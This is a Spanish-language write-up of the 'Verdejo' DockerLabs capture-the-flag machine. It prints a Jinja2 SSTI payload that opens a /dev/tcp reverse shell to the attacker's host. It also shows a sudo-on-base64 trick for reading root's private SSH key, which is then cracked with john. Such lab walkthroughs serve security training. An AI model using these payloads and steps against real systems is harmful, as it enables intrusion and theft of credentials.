# Verdejo (DockerLabs) — Writeup

Dificultad: fácil

La máquina Verdejo es el típico ejemplo de que no importa lo bien que blindes una puerta principal si te dejas la ventana del sótano abierta. Tenemos un servicio web en Flask que es básicamente un coladero y una configuración de sudo que, sinceramente, es para que el administrador se lo haga mirar. Nada complicado, pero hay que hilar fino para no perderse.

IP de laboratorio: `172.17.0.2`

---

## Planteamiento

Vamos a empezar escaneando el entorno para localizar los servicios expuestos. Una vez identificada la web vulnerable, lanzaremos un payload de SSTI para conseguir una shell, y finalmente aprovecharemos un binario con permisos de sudo para escalar privilegios leyendo la clave privada de root.

---

## Paso 0: desplegar el laboratorio

```bash
unzip verdejo.zip
sudo bash auto_deploy.sh verdejo.tar
```

---

## Paso 1: escaneo de puertos

```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 172.17.0.2
```

El escaneo nos devuelve tres puertos abiertos: el 22 para SSH, el 80 con un servidor Apache estándar y el 8089. Este último corre un servicio Flask que huele a problema desde lejos. Es ahí donde vamos a centrar los esfuerzos, porque los servicios web hechos a medida en entornos de laboratorio suelen ser donde está la fiesta.

---

## Paso 2: explotación de SSTI

Al navegar al puerto 8089, veo un parámetro llamado 'user'. Pruebo a meterle una operación matemática básica tipo `{{7*7}}` y, efectivamente, el servidor me devuelve un 49. Estamos ante una inyección de plantillas del lado del servidor de libro.

Para sacar provecho, preparo un payload sencillo para ejecutar comandos mediante Python. La idea es abrir una reverse shell hacia mi máquina:

```bash
{{self.__init__.__globals__.__builtins__.__import__('os').popen('bash -c "bash -i >& /dev/tcp/172.17.0.1/4444 0>&1"').read()}}
```

Pongo un listener en mi máquina con `nc -lvnp 4444` y disparo la petición. Conexión recibida. Ya estoy dentro como el usuario verde.

---

## Paso 3: escalada de privilegios

Ya tengo acceso, así que lo primero es ver qué puedo hacer sin poner mi contraseña. Tiro un `sudo -l` y me encuentro con un regalo: puedo ejecutar `/usr/bin/base64` como root sin pedir clave. 

El plan es sencillo. Si puedo ejecutar `base64` como root, puedo leer cualquier archivo del sistema codificándolo en base64 para que se muestre por pantalla. Voy a por la llave privada de root:

```bash
sudo /usr/bin/base64 /root/.ssh/id_rsa
```

Copio el churro de caracteres, lo decodifico en mi máquina y lo guardo en un archivo llamado `id_rsa`. Ahora toca romper la passphrase. Uso `ssh2john` para preparar el hash y después `john` con el diccionario por defecto:

```bash
python3 /opt/john/ssh2john.py id_rsa > hash.txt
john hash.txt
```

Me saca la clave `honda1`. Ya solo queda entrar por SSH como root usando esa llave.

```bash
ssh -i id_rsa root@172.17.0.2
```

---

## Conclusión

Esta máquina es un recordatorio de que confiar en la entrada del usuario es el error más común que existe. El SSTI no es algo que se vea todos los días en producción, pero cuando aparece, es un "game over" inmediato para el servidor.

Lo que más me ha hecho gracia es lo del binario `base64` en el sudoers. A veces nos obsesionamos con buscar vulnerabilidades en el kernel o exploits complejos, y al final la respuesta está en un permiso mal configurado que le regala al atacante acceso total al sistema. Esas son las cosas que, si trabajas en administración de sistemas, te dan pesadillas.

---

Basado en el writeup de borazuwarah: https://seguridad.pabloramirez.es/writeup.php?id=60
